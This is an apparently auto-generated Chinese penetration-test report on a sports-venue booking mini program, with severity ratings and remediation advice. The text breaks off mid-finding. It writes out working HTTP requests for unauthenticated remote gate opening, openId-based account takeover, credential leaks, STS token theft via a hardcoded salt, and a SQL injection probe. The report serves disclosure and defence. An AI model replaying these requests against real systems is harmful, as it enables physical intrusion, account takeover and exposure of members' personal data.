# 某体育场馆预约小程序（脱敏样例）

> 生成时间: 2026-11-20 22:27:16
> 目标: 某微信小程序（appid 已脱敏）

## 风险统计

- **严重**: 3
- **高危**: 3
- **低危**: 1
- **信息**: 3

## 发现详情

### 1. [严重] 门禁远程开门接口未授权访问（可远程开启任意场馆闸机）

**漏洞描述:**

小程序业务域 target2.example.com 的门禁控制接口 /prod-api/api/hardware/hardwareGateOpt（POST，application/json）位于 Spring Security permitAll 白名单，无任何登录态校验（无 token 参数、无 Authorization/Cookie 要求）。请求体包含 mqttId（门禁设备标识）、receiveMsg（扫码/凭证内容）、openType、merchantId、shopId 等字段，服务端接收后直接向 mqttId 对应的门禁硬件下发指令，仅依赖请求体自带的设备标识寻址，无设备归属与会话绑定校验。实测无凭证请求到达业务层（返回业务错误 errno 500「该设备未在场馆注册」而非 401），证明鉴权缺失；对照的合法注册设备将直接执行开门指令。

**漏洞复现:**

1) 无凭证调用：POST https://target2.example.com/prod-api/api/hardware/hardwareGateOpt，请求体 {"mqttId":"pentest-fake-mqtt-0001","receiveMsg":"INVALID-QRCODE-0000","openType":1,"merchantId":"8425379251412377600","shopId":"8425379251412377600"}，不携带任何 token/Cookie（credentials_sent 为空）；
2) 服务端未返回 401，而是进入业务逻辑返回 {"errno":500,"errmsg":"该设备未在场馆注册"}，证明鉴权缺失、请求直达门禁指令下发逻辑；
3) 将 mqttId 替换为真实注册的门禁设备标识即可触发开门指令下发（openType=1 为开门操作），参数 merchantId/shopId 可从小程序公开流量与 queryMerchantById 响应获取。

_请求包_

```http
POST /prod-api/api/hardware/hardwareGateOpt HTTP/1.1
Host: target2.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 NetType/WIFI MicroMessenger/7.0.20.1781(0x6700143B) WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/
Content-Type: application/json
X-Merchant-Id: 8425379251412377600

{"mqttId":"pentest-fake-mqtt-0001","receiveMsg":"INVALID-QRCODE-0000","openType":1,"merchantId":"8425379251412377600","shopId":"8425379251412377600"}
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Fri, 20 Nov 2026 14:03:55 GMT
content-type: application/json;charset=UTF-8
transfer-encoding: chunked
connection: keep-alive
vary: accept-encoding,origin,access-control-request-headers,access-control-request-method,accept-encoding
expires: 0
pragma: no-cache
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
cache-control: no-cache, no-store, max-age=0, must-revalidate
content-encoding: gzip
set-cookie: SERVERID=（已脱敏）|1795183435|1795183435;Path=/

{"errno": 500, "errmsg": "该设备未在场馆注册"}
```

**漏洞危害:**

攻击者无需任何身份凭证即可调用该接口，枚举/猜测有效 mqttId 设备标识后可远程触发场馆任意门禁开门，实现物理未授权进入；配合 openId 登录接管获取的会员身份还可伪造扫码内容通过闸机验证。属于可直接转化为物理世界危害的高危漏洞。

**修复建议:**

1) 将 hardwareGateOpt 移出 permitAll 白名单，强制要求有效的 roomMini token 会话并校验设备与商户/门店的归属关系；2) mqttId 设备标识改为不可枚举的强随机值并增加防重放（nonce+时间戳签名）；3) 对开门指令增加频次限制与异常行为告警（同一 IP/会话高频探测设备 ID 时阻断）；4) 对该接口增加操作审计日志，开门事件绑定会员身份以便追溯。

### 2. [严重] 商户配置接口未授权访问泄露 appSecret/支付商户号/法人手机号

**漏洞描述:**

小程序业务域接口 /prod-api/room/mini/queryMerchantById（GET，参数 appId=小程序 appid）位于 permitAll 白名单，无需任何登录态即可查询任意商户的完整配置记录。响应中直接返回微信小程序 appSecret（值 （已脱敏））、encodingAesKey（426556479）、支付商户号 merchantNo（399231220498525）、法人与运营人员姓名及手机号（王** 138****6427 / 徐纯）、微信主体信息（梅州市体育有限公司）等机密字段，属于敏感字段未脱敏 + 接口未鉴权的双重缺陷。

**漏洞复现:**

1) 无凭证请求：GET https://target2.example.com/prod-api/room/mini/queryMerchantById?appId=wxXXXXXXXXXXXXXXXX，不带任何 token/Cookie（credentials_sent 为空）；
2) 返回 HTTP 200 {"errno":200,..."appSecret":"（已脱敏）","encodingAesKey":"（已脱敏）","merchantNo":"（已脱敏）","person":"王**","phone":"138****6427",...}；
3) 更换 appId 为平台其他小程序 id 可遍历获取其他商户的同等配置信息。

**敏感信息位置:**

| 所在文件 | 敏感内容 |
|---|---|
| decompiled/wxXXXXXXXXXXXXXXXX/app-service.js:190 | function d(){var e=(new Date).getTime(),t=e+"hardware-upload-?target2#-secret";return{timestamp:e,sign:o.default.MD5(t).toString()}}（STS 签名盐值硬编码示例，证明反编译源码可得；appSecret 等机密由 /prod-api/room/mini/queryMerchantById 响应泄露，见网络报文） |

**漏洞危害:**

1) appSecret 泄露可直接调用微信接口（换取 access_token、下发订阅消息、生成带参二维码、JS-SDK 签名），可向全部会员推送钓鱼消息、冒充小程序身份；2) 支付商户号 merchantNo 为支付回调伪造/订单支付体系进一步攻击提供素材；3) 商户法人姓名、手机号等个人信息批量枚举（遍历 appid）构成大规模个人信息泄露；4) 该接口为多租户 SaaS 通用接口，更换 appId 参数可横向获取平台上其他所有场馆商户的同等机密，影响整个云铺 SaaS 平台。

**修复建议:**

1) 从接口响应中彻底移除 appSecret、encodingAesKey、mchKey 等机密字段（服务端 DTO 白名单过滤，前端初始化仅需 enterpriseId 等公开字段）；2) 将 queryMerchantById 移出 permitAll 白名单，要求会话 token 且校验其归属商户；3) appId 参数与商户绑定关系需校验，禁止跨租户遍历查询；4) 立即在微信公众平台重置该 appSecret，评估泄露期间微信接口被滥用的日志。

### 3. [严重] openId 登录接口未校验微信凭证（openId 即凭据，任意会员账号接管）

**漏洞描述:**

微信登录态换取会话接口 /prod-api/room/smallProgram/smallOpenIdLogin（POST，application/json）位于 permitAll 白名单，鉴权完全信任客户端提交的 openId 明文：请求体仅需 {appId, openId, merchantId, shopId}，服务端不校验任何微信侧凭证（无 code2Session 换取、无 session_key 验证），直接按 openId 查找已注册小程序用户并签发该用户的会话 token（roomMini-{32hex}）。微信官方设计中小程序前端无法安全保管 openId 之外的凭证，openId 本身不应作为唯一身份凭据；该接口将其当作用户名密码使用。

**漏洞复现:**

1) 无凭证调用：POST https://target2.example.com/prod-api/room/smallProgram/smallOpenIdLogin，请求体 {"appId":"wxXXXXXXXXXXXXXXXX","openId":"o（已脱敏）","merchantId":"8425379251412377600","shopId":"8425379251412377600"}（openId 为目标会员真实 openId）；
2) 服务端返回 HTTP 200 {"errno":200,..."token":"roomMini-（已脱敏）",..."mobile":"178****1423"...}，直接签发该会员的会话 token 并回显绑定手机号；
3) 对照实验：伪造未注册 openId（pentest-fake-openid-1234567890abcdef）返回 errno 401「授权获取微信标识已失效」，证明接口仅对已注册 openId 发 token（不自动注册），攻击对象为全部已注册会员；
4) 换发的 token 可直接调用 smallMember 等业务接口完成接管链路（见「会员信息查询」漏洞）。

_请求包_

```http
POST /prod-api/room/smallProgram/smallOpenIdLogin HTTP/1.1
Host: target2.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 NetType/WIFI MicroMessenger/7.0.20.1781(0x6700143B) WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/
Content-Type: application/json
X-Merchant-Id: 8425379251412377600

{"appId":"wxXXXXXXXXXXXXXXXX","openId":"o（已脱敏）","merchantId":"8425379251412377600","shopId":"8425379251412377600"}
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Fri, 20 Nov 2026 13:32:43 GMT
content-type: application/json;charset=UTF-8
transfer-encoding: chunked
connection: keep-alive
vary: accept-encoding,origin,access-control-request-headers,access-control-request-method,accept-encoding
expires: 0
pragma: no-cache
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
cache-control: no-cache, no-store, max-age=0, must-revalidate
content-encoding: gzip
set-cookie: SERVERID=（已脱敏）|1795181563|1795181563;Path=/

{"errno": 200, "data": {"memId": "散客", "cardType": 0, "memCardNo": null, "memName": "散客", "sex": null, "mobile": "178****1423", "idCardNo": null, "icCardNo": null, "birthday": null, "birthdayMd": null, "passWord": null, "state": null, "levelId": "散客", "levelName": "散客", "regDate": null, "passDate": null, "pointsZeroDate": null, "staffId": null, "staffName": null, "isGiveCoupon": null, "giveCouponNum": null, "isBindFace": null, "delayDate": null, "billHour": null, "billTimes": null, "totalCount": null, "totalCountDisplay": null, "totalCountRaw": null, "money": 0.0, "moneyRaw": null, "points": null, "pointsRaw": null, "totalPay": null, "totalBuy": null, "remainderMoney": null, "remainderConsume": null, "remainderReTimes": null, "remainderCsTimes": null, "fromLevelId": null, "beShopId": null, "beShopName": null, "lastBuyTime": null, "cardMoney": null, "faceImage": "https://img2.example.com/defaultImg.png", "faceToken": null, "faceDateTime": null, "operationId": null, "operationName": null, "merchantId": null, "shopId": null, "shopName": null, "createDate": null, "createTime": null, "updateTime": null, "remark": null, "customFiled": null, "deleted": null, "passMoney": null, "roomMemLevel": null, "roomMiniUser": null, "roomMemPayLog": null, "successMsg": null, "sendFlag": null, "memIds": null, "cardIds": null, "appId": null, "token": "roomMini-（已脱敏）", "roomShop": {"operationId": null, "operationName": null, "merchantId": null, "shopId": "8425379251412377600", "shopName": null, "createDate": null, "createTime": null, "updateTime": null, "remark": null, "deleted": null, "cBeginTime": null, "cEndTime": null, "params": {}, "shopAddress": null, "shopArea": null, "linkMan": null, "linkMobile": null, "messageNumber": null, "onlineState": null, "onlineTime": null, "lightType": null, "gateType": null, "onlinePayment": null, "shopMtId": null, "shopMtName": null, "shopMtAddress": null, "shopMtTime": null, "shopDyId": null, "shopDyName": null, "shopDyAccountId": null, "shopDyAddress": null, "shopDyTime": null, "eventSign": null, "eventLicense": null, "eventLicenseName": null, "eventLicenseCode": null, "eventLegalName": null, "eventLegalCardFront": null, "eventLegalCardBack": null, "eventLegalCard": null, "eventLegalMobile": null, "auditBy": null, "auditContent": null, "roomLogo": null, "roomInfo": null, "businessTime": null, "longitude": null, "latitude": null, "reviewStatus": null, "shopOrder": null, "cameraSn": null, "shopTag": null, "shopBookingNotice": null, "shopTicketNotice": null, "shopDeskLimitRule": null, "customTitle": null, "customLogoImage": null, "customBackImage": null, "customFirstLogo": null, "customSecondLogo": null, "customIcon": null, "customIsNotice": null, "customIsShowSix": null, "customIsShowSys": null, "supportBooking": null, "yqdqCode": null, "yqdqPageView": null, "serverStatus": null, "serverVersion": null, "serverValidDate": null, "serverType": null, "lastOperateTime": null, "merchantName": null, "customId": null, "customName": null, "agentId": null, "agentName": null, "oldShopName": null, "nameReviewStatus": null, "nameReviewRemark": null, "namePushTime": null, "stringingCode": null, "mainPhone": null, "fastSearch": false, "password": null, "bookingDate": null, "bookingBegin": null, "bookingEnd": null, "shopIds": null, "roomWeChartAd": null, "distance": null, "sort": null, "serverBeginTime": null, "serverEndTime": null, "lastOperateBeginTime": null, "lastOperateEndTime": null, "regBeginTime": null, "regEndTime": null, "offset": null, "limit": null, "qrCode": null, "receiptCode": null, "receiptCount": null, "appDealId": null, "merchantQrCode": null, "majorId": null}, "code": null, "encryptedData": null, "iv": null, "key": null, "inviteShortCode": null, "studentPhone": null, "nickName": "test", "gender": null, "avatarUrl": null, "couponsNum": null, "memCardNum": 0, "terminalNum": null, "cardTypeStr": null, "goodsName": null, "price": null, "entrancePrice": null, "templateId": null, "isFace": null, "printFlag": null, "useNum": null, "wxType": null, "memCardIds": null, "levelIds": null, "delayType": null, "delayValue": null, "merchantName": null, "queryShopId": null, "roomEntryRules": null, "roomEntryReport": null, "isExactSearch": null, "isCountEntry": null, "openId": "o（已脱敏）", "isFilterNoCount": null, "sortField": null, "sortOrder": null, "changeCardNo": null, "isQueryCount": null, "rcScanBillType": null, "isFilterForever": null, "suspendEndDate": null, "suspendStartDate": null, "isAutoDelay": null, "isFilterPassDate": null, "reconfirm": null, "isNewRegister": null, "cstartTime": null, "cendTime": null, "cbeginTime": null, "bstartTime": null, "pstartTime": null, "lendTime": null, "qstartTime": null, "lstartTime": null, "qendTime": null, "qstartPoints": null, "qendPoints": null, "bendTime": null, "pendTime": null, "mendMoney": null, "mstartMoney": null}, "errmsg": "操作成功"}
```

**漏洞危害:**

攻击者获取任意会员的 openId 后（openId 可通过订单分享页、会员卡分享、历史流量日志、钓鱼诱导等方式获得）即可接管该会员账号：查询会员信息（绑定手机号、姓名、会员卡余额）、订单与消费记录、会员卡余额消费、订场下单等。属于无需密码与微信交互的完整账号接管（BOLA/ATO），影响全部已注册会员。

**修复建议:**

1) 登录必须走微信标准 code2Session 流程：前端提交 wx.login 的 code，服务端调微信 jscode2session 换取 openid/session_key，禁止信任客户端上报的 openId；2) openId 仅作为数据库内部关联键，绝不作为接口入参身份凭据；3) 已发会话增加设备指纹/IP 变化检测，异常登录强制重新走微信授权；4) 排查并吊销可能已被接管的会员会话。

### 4. [高危] 阿里云 OSS STS 临时凭证未授权获取（盐值硬编码+无登录校验）

**漏洞描述:**

STS 临时凭证接口 /prod-api/api/aliyun/sts/token（GET，hw2.example.com）无需登录态，仅校验自定义签名 sign=MD5(timestamp+"hardware-upload-?target2#-secret")，而盐值 hardware-upload-?target2#-secret 硬编码于小程序反编译产物 app-service.js 中（ossUploadFile 模块的 d() 函数），攻击者可自行计算合法签名。该接口返回的 STS 凭证可直接读写阿里云 OSS bucket target2（oss-cn-shanghai），credential 有效期 1 小时且可无限次重新获取。

**漏洞复现:**

1) 本地计算签名：sign=MD5("1795178879955"+"hardware-upload-?target2#-secret")=（已脱敏）（盐值取自反编译源码）；
2) 无凭证请求：GET https://hw2.example.com/prod-api/api/aliyun/sts/token?timestamp=1795178879955&sign=（已脱敏），不带任何登录态（credentials_sent 为空）；
3) 返回 HTTP 200 {"errno":200,"data":{"accessKeyId":"STS.NZoSyDBnpjRVxFR6jq2AHbzCe","accessKeySecret":"（已脱敏）","securityToken":"CAIS****（已脱敏）...（长令牌）","bucketName":"target2","endpoint":"oss-cn-shanghai.aliyuncs.com","expiration":"2026-11-20T13:48:06Z"}}；
4) 凭证有效期 1 小时，过期后重算 timestamp+sign 即可再次获取，形成持久化存储访问通道。

**敏感信息位置:**

| 所在文件 | 敏感内容 |
|---|---|
| decompiled/wxXXXXXXXXXXXXXXXX/app-service.js:190 | function d(){var e=(new Date).getTime(),t=e+"hardware-upload-?target2#-secret";return{timestamp:e,sign:o.default.MD5(t).toString()}} —— STS 请求签名盐值硬编码，攻击者可复算 sign 通过校验 |

**漏洞危害:**

攻击者获取 STS 凭证后可直接读写 OSS bucket target2：1) 上传任意文件至场馆图片域（img2.example.com 同源存储），实现钓鱼页/恶意内容托管与存储污染；2) 遍历/下载 bucket 内其他商户与会员的敏感文件（会员照片、身份证、营业执照等经小程序上传的业务文件）；3) 篡改/覆盖已有对象破坏业务数据。凭证 1 小时有效但可循环获取，形成持续可利用的存储层未授权访问。

**修复建议:**

1) STS 凭证下发必须绑定用户会话（要求 token），并按用户/商户限定 RAM Policy 权限（最小化到该用户的上传前缀目录，禁止 ListObjects/GetObject 全局权限）；2) 签名校验盐值不得硬编码于前端产物，改用服务端会话绑定或下机签发；3) 为 bucket 配置严格 CORS 与防盗链，开启 OSS 操作日志审计；4) 立即轮换该 RAM 角色策略，检查近期异常上传/下载记录。

### 5. [高危] 订单与消费记录查询接口未授权访问（token 完全不校验）

**漏洞描述:**

订单/充值/入场记录查询接口 /prod-api/room/minOrder/queryOrder（GET，参数 shopId/page/limit）位于 permitAll 白名单，不校验任何会话凭证：无 token、伪造 token（invalid-token-xyz-123）、任意陌生 token 均返回 HTTP 200 errno 200「查询成功」。该接口按 shopId 参数寻址，攻击者更换 shopId 即可查询云铺 SaaS 平台上任意接入商户的订单数据。因当前测试账号（散客）无历史订单，返回数据为空列表；但接口对请求来源零校验的事实已通过三组对照实验（无 token/伪造 token/带有效 token 均返回 200 查询成功）实锤，会员账户的订单、充值记录、入场记录在此鉴权模型下无任何来源隔离。

**漏洞复现:**

1) 无凭证请求：GET https://target2.example.com/prod-api/room/minOrder/queryOrder?shopId=8425379251412377600&page=1&limit=5，不带任何 token；
2) 返回 HTTP 200 {"total":0,"data":[],"errno":200,"errmsg":"查询成功"}；
3) 伪造 token 对照：GET .../queryOrder?shopId=8425379251412377600&page=1&limit=5&token=invalid-token-xyz-123 同样返回 {"total":0,"data":[],"errno":200,"errmsg":"查询成功"}；
4) 三组对照（无 token/伪造 token/有效 token）均以 errno 200 正常处理，证明接口对调用者身份零校验，更换 shopId 即可查询任意商户订单。

_请求包_

```http
GET /prod-api/room/minOrder/queryOrder?shopId=8425379251412377600&page=1&limit=5&token=roomMini-（已脱敏） HTTP/1.1
Host: target2.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) MicroMessenger/7.0.20.1781(0x67001435) XWEB/9135 Chrome/122.0.0.0 Safari/537.36
Referer: https://servicewechat.com/
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Fri, 20 Nov 2026 13:17:49 GMT
content-type: application/json
transfer-encoding: chunked
connection: keep-alive
vary: accept-encoding,origin,access-control-request-headers,access-control-request-method,accept-encoding
expires: 0
pragma: no-cache
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
cache-control: no-cache, no-store, max-age=0, must-revalidate
content-encoding: gzip
set-cookie: SERVERID=（已脱敏）|1795180669|1795180669;Path=/

{"total": 0, "data": [], "errno": 200, "errmsg": "查询成功"}
```

_请求包_

```http
GET /prod-api/room/minOrder/queryOrder?shopId=8425379251412377600&page=1&limit=5&token=invalid-token-xyz-123 HTTP/1.1
Host: target2.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) MicroMessenger/7.0.20.1781(0x67001435) XWEB/9135 Chrome/122.0.0.0 Safari/537.36
Referer: https://servicewechat.com/
X-Merchant-Id: 8425379251412377600
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Fri, 20 Nov 2026 13:19:11 GMT
content-type: application/json
transfer-encoding: chunked
connection: keep-alive
vary: accept-encoding,origin,access-control-request-headers,access-control-request-method,accept-encoding
expires: 0
pragma: no-cache
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
cache-control: no-cache, no-store, max-age=0, must-revalidate
content-encoding: gzip
set-cookie: SERVERID=（已脱敏）|1795180751|1795180751;Path=/

{"total": 0, "data": [], "errno": 200, "errmsg": "查询成功"}
```

**漏洞危害:**

1) 遍历/枚举 shopId 可横向批量拉取平台上全部场馆的交易数据（订单金额、消费时间线、支付流水），构成跨租户商业数据泄露；2) 对目标场馆而言，任何匿名者可查询其全部会员订单与消费记录（含订单归属会员标识），形成个人消费行为画像；3) 同前缀的 queryRechargeLog（充值记录）/queryEntryReport（入场记录）共享同一鉴权模型，泄露面进一步扩大至充值金额与入场行踪。

**修复建议:**

1) 将 minOrder/* 查询接口移出 permitAll 白名单，强制要求有效 roomMini token 并校验 token 与所查询 shopId 的归属关系（会员仅能查询自己的订单）；2) 禁止以客户端可控的 shopId 作为数据隔离边界，服务端从会话推导商户归属；3) 对 queryRechargeLog/queryEntryReport 等同族接口同步整改并全量排查 permitAll 白名单中的业务接口；4) 增加匿名高频查询的限流与告警。

### 6. [高危] 会员信息查询接口信任客户端自报 token（会员档案含手机号可被接管读取）

**漏洞描述:**

会员信息查询接口 /prod-api/room/smallProgram/smallMember（POST，application/json）的鉴权仅依赖请求体中客户端自报的 token 字符串（roomMini-{32hex}），服务端不结合任何微信侧凭证验证持有者身份。配合 openId 登录接口的凭证缺陷，攻击者只需知道会员 openId 即可通过 smallOpenIdLogin 换发该会员的有效 token，再携带此 token 调用 smallMember 获取其完整会员档案：绑定手机号、姓名、会员卡类型/卡号、储值余额（money）、积分、次卡余次（billTimes）、注册时间及门店运营配置等字段。

**漏洞复现:**

1) 携带换发的有效 token 调用：POST https://target2.example.com/prod-api/room/smallProgram/smallMember body {"shopId":"8425379251412377600","wxType":0,"token":"roomMini-（已脱敏）"}（token 获取过程见「openId 登录接口未校验微信凭证」漏洞条目）；
2) 返回 HTTP 200 {"errno":200,"data":{"memName":"散客","mobile":"178****1423","nickName":"test","money":0.0,...,"roomShop":{...完整门店运营配置...}}}；
3) 对照实验：伪造 token=roomMini-ffffffffffffffffffffffffffffff 返回 errno 401「授权获取微信标识已失效」，证明接口仅校验 token 字符串有效性而不校验持有者身份，接管链路完整成立。

_请求包_

```http
POST /prod-api/room/smallProgram/smallMember HTTP/1.1
Host: target2.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 NetType/WIFI MicroMessenger/7.0.20.1781(0x6700143B) WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/
Content-Type: application/json
X-Merchant-Id: 8425379251412377600

{"shopId":"8425379251412377600","wxType":0,"token":"roomMini-（已脱敏）"}
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Fri, 20 Nov 2026 13:53:36 GMT
content-type: application/json;charset=UTF-8
transfer-encoding: chunked
connection: keep-alive
vary: accept-encoding,origin,access-control-request-headers,access-control-request-method,accept-encoding
expires: 0
pragma: no-cache
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
cache-control: no-cache, no-store, max-age=0, must-revalidate
content-encoding: gzip
set-cookie: SERVERID=（已脱敏）|1795182816|1795182816;Path=/

{"errno": 200, "data": {"memId": null, "cardType": null, "memCardNo": null, "memName": "散客", "sex": null, "mobile": "178****1423", "idCardNo": null, "icCardNo": null, "birthday": null, "birthdayMd": null, "passWord": null, "state": null, "levelId": null, "levelName": null, "regDate": null, "passDate": null, "pointsZeroDate": null, "staffId": null, "staffName": null, "isGiveCoupon": null, "giveCouponNum": null, "isBindFace": null, "delayDate": null, "billHour": null, "billTimes": null, "totalCount": null, "totalCountDisplay": null, "totalCountRaw": null, "money": null, "moneyRaw": null, "points": null, "pointsRaw": null, "totalPay": null, "totalBuy": null, "remainderMoney": null, "remainderConsume": null, "remainderReTimes": null, "remainderCsTimes": null, "fromLevelId": null, "beShopId": null, "beShopName": null, "lastBuyTime": null, "cardMoney": null, "faceImage": null, "faceToken": null, "faceDateTime": null, "operationId": null, "operationName": null, "merchantId": "8425379251412377600", "shopId": null, "shopName": null, "createDate": null, "createTime": null, "updateTime": null, "remark": null, "customFiled": null, "deleted": null, "passMoney": null, "roomMemLevel": null, "roomMiniUser": null, "roomMemPayLog": null, "successMsg": null, "sendFlag": null, "memIds": null, "cardIds": null, "appId": null, "token": null, "roomShop": {"operationId": "8425379251412377600", "operationName": "王**", "merchantId": "8425379251412377600", "shopId": "8425379251412377600", "shopName": "体育馆", "createDate": null, "createTime": "2023-12-19 17:12:42", "updateTime": "2026-11-20 18:56:51", "remark": null, "deleted": null, "cBeginTime": null, "cEndTime": null, "params": {}, "shopAddress": "广东省梅州市兴宁市体育馆（第十小学斜对面）", "shopArea": "广东省/梅州市/兴宁市,44/4414/441481", "linkMan": "客服", "linkMobile": "180****7219", "messageNumber": null, "onlineState": 1, "onlineTime": "2025-05-13 09:32", "lightType": 2, "gateType": 1, "onlinePayment": 1, "shopMtId": null, "shopMtName": null, "shopMtAddress": null, "shopMtTime": null, "shopDyId": null, "shopDyName": null, "shopDyAccountId": null, "shopDyAddress": null, "shopDyTime": null, "eventSign": "【云铺网络】", "eventLicense": null, "eventLicenseName": null, "eventLicenseCode": null, "eventLegalName": null, "eventLegalCardFront": null, "eventLegalCardBack": null, "eventLegalCard": null, "eventLegalMobile": null, "auditBy": null, "auditContent": null, "roomLogo": "https://img2.example.com/room/8425379251412377600/429a69d6-09d4-463c-9757-b4e01de5633e.jpg", "roomInfo": "<p><strong>欢迎光临体育馆！场馆位于兴宁南部新城中心，场地拥有大量停车位！场馆地面采用赛事级地胶+弹力运动地垫和防眩目灯光</strong></p>", "businessTime": "08:00-22:00", "longitude": "115.72908099811912", "latitude": "24.118201758044762", "reviewStatus": 1, "shopOrder": 0, "cameraSn": "2026062900502007020011598458", "shopTag": "[]", "shopBookingNotice": "<h3><strong class=\"ql-size-huge\" style=\"color: rgb(230, 0, 0);\">温馨提示：</strong><strong class=\"ql-size-large\">确定付款成功后场地</strong><strong class=\"ql-size-huge\" style=\"color: rgb(230, 0, 0);\">无法取消，无法退款！！！</strong></h3><h3><strong class=\"ql-size-huge\" style=\"color: rgb(230, 0, 0);\">温馨提示：</strong><strong class=\"ql-size-large\">确定付款成功后场地</strong><strong class=\"ql-size-huge\" style=\"color: rgb(230, 0, 0);\">无法取消，无法退款！！！</strong></h3><h3><strong class=\"ql-size-huge\" style=\"color: rgb(230, 0, 0);\">温馨提示：</strong><strong class=\"ql-size-large\">确定付款成功后场地</strong><strong class=\"ql-size-huge\" style=\"color: rgb(230, 0, 0);\">无法取消，无法退款！！！</strong></h3><p>   <img src=\"https://bucket2.oss-cn-shanghai.aliyuncs.com/e6912ba0-239b-4552-b99d-59c5da1a7de0.png\"></p>", "shopTicketNotice": "<h2><strong>     入馆须知</strong></h2><p><strong>1.</strong>一人一票，凭票入馆，一经核销，概不退票。</p><p><strong>2.</strong>1米以下儿童必须大人陪同下水看护，下水的大人也须购票，看护不当发生问题本馆概不负责。</p><p><strong>3.</strong>入馆下水游玩必须穿泳衣;下水游玩前必须过冲水池冲洗。</p><p><strong>4.</strong>馆区开放时间为: 10点-21点30分。每日12点-14点换水、消毒和清理保洁等，届时馆区将清场，游客不能在馆区逗留。</p><p><strong>5.</strong>不能带尖锐物品玩耍;不能一边吃、喝东西一边玩耍;玩耍时要有礼貌，不能互相推拉。</p><p><strong>6.</strong>请遵照为确保您安全及维持秩序而发出的所有告示及工作人员指引和安排。</p><p><strong>7.</strong>禁止携带宠物、危险品等入馆;进馆后，请放慢脚步，避免碰撞;请保管好您的随身物品，如有遗失，自行负责。</p><p><strong>8.</strong>游客必须遵守游泳馆相关规则及了解各游乐项目规则后进行游玩，如由于游客不遵守相关规则或其他任何自身的原因导致游客任何财物损失或人身损害的均由游客自行负责。</p><p><strong>9.</strong>被医学上鉴定为不适宜参加激烈运动者以及被医学上鉴定为不适宜参加本馆运动的其他人员谢绝入馆。</p><p><strong>10.</strong>为保证游玩安全和游玩质量，游泳馆超过最多可容纳人员数量时，可能限制入馆;并按照出馆的游客人数比例进行入馆安排。</p><p><strong>11.</strong>因暴雨、雷电、台风等恶劣天气因素，我馆可能会在无法预先通知的情况下，暂停或停止馆内游乐设施开放;入馆后，我馆不会因以上因素而实行门票延期或退票措施。</p>", "shopDeskLimitRule": null, "customTitle": null, "customLogoImage": null, "customBackImage": null, "customFirstLogo": null, "customSecondLogo": null, "customIcon": null, "customIsNotice": 0, "customIsShowSix": 0, "customIsShowSys": 0, "supportBooking": "1,3,5", "yqdqCode": "https://img2.example.com/other/55667788/484a5e51-81be-48f1-8688-e8119348c919.png", "yqdqPageView": 0, "serverStatus": "0", "serverVersion": 9, "serverValidDate": "2030-04-03", "serverType": 1, "lastOperateTime": "2026-11-20 18:56:51", "merchantName": "体育馆", "customId": "8326390703152275456", "customName": "（姓名已脱敏）", "agentId": "8888", "agentName": "云铺网络", "oldShopName": "体育馆", "nameReviewStatus": 1, "nameReviewRemark": null, "namePushTime": null, "stringingCode": "https://img2.example.com/room/8425379251412377600/468239cb-978a-459e-a45b-e561f1f6a1bb.png", "mainPhone": null, "fastSearch": false, "password": null, "bookingDate": null, "bookingBegin": null, "bookingEnd": null, "shopIds": null, "roomWeChartAd": null, "distance": null,
```

**漏洞危害:**

1) 会员个人敏感信息（手机号、姓名、余额、积分、次卡）被任意第三方读取，构成大规模个人信息泄露与精准营销/钓鱼素材；2) 结合 token 有效期内对会员卡/储值的操作接口，可进一步实施余额消费等资产侵害；3) openId 泄露即等于账号完全失守，会员无法感知、无法自行重置。

**修复建议:**

1) token 签发时绑定微信侧凭证摘要（openid+session_key 派生），请求时服务端二次校验持有者而非仅比对字符串；2) smallMember 等敏感查询接口增加风控（异地/异常 UA/高频读取时要求重新微信授权）；3) 响应脱敏：手机号中间四位掩码、卡号/余额按最小必要字段返回；4) 与 openId 登录漏洞（见对应条目）一并整改登录链路。

### 7. [低危] 学员查询接口仅限 POST 且按手机号查询存在枚举设计风险

**漏洞描述:**

漏洞验证期间同时确认：学员查询接口 /prod-api/room/train/queryStudentByMobile 仅接受 POST 方法（GET 返回 errno 500「不支持的请求方法」）。该接口语义为按手机号查询学员档案，若在无额外会话绑定的情况下实现为「按手机号精确查询」，存在手机号枚举获取学员信息的潜在风险；本轮已通过 POST 方式验证该商户下无学员数据（本人测试号与任意手机号均返回空列表），未能复现实害，故作为设计风险记录。

**漏洞复现:**

1) GET https://target2.example.com/prod-api/room/train/queryStudentByMobile?mobile=178****1423&shopId=8425379251412377600 返回 {"errno":500,"errmsg":"不支持的请求方法"}；
2) 改用 POST 携带 token 请求合法手机号与任意他人手机号（138****8000），均返回 {"errno":200,"data":[]}（该商户无学员数据）；
3) 注入测试 payload（178****1423' OR '1'='1）同样正常返回空列表，无注入迹象；
4) 因无学员数据无法实证信息泄露，按设计风险记录并建议整改。

_请求包_

```http
GET /prod-api/room/train/queryStudentByMobile?mobile=178****1423&shopId=8425379251412377600 HTTP/1.1
Host: target2.example.com
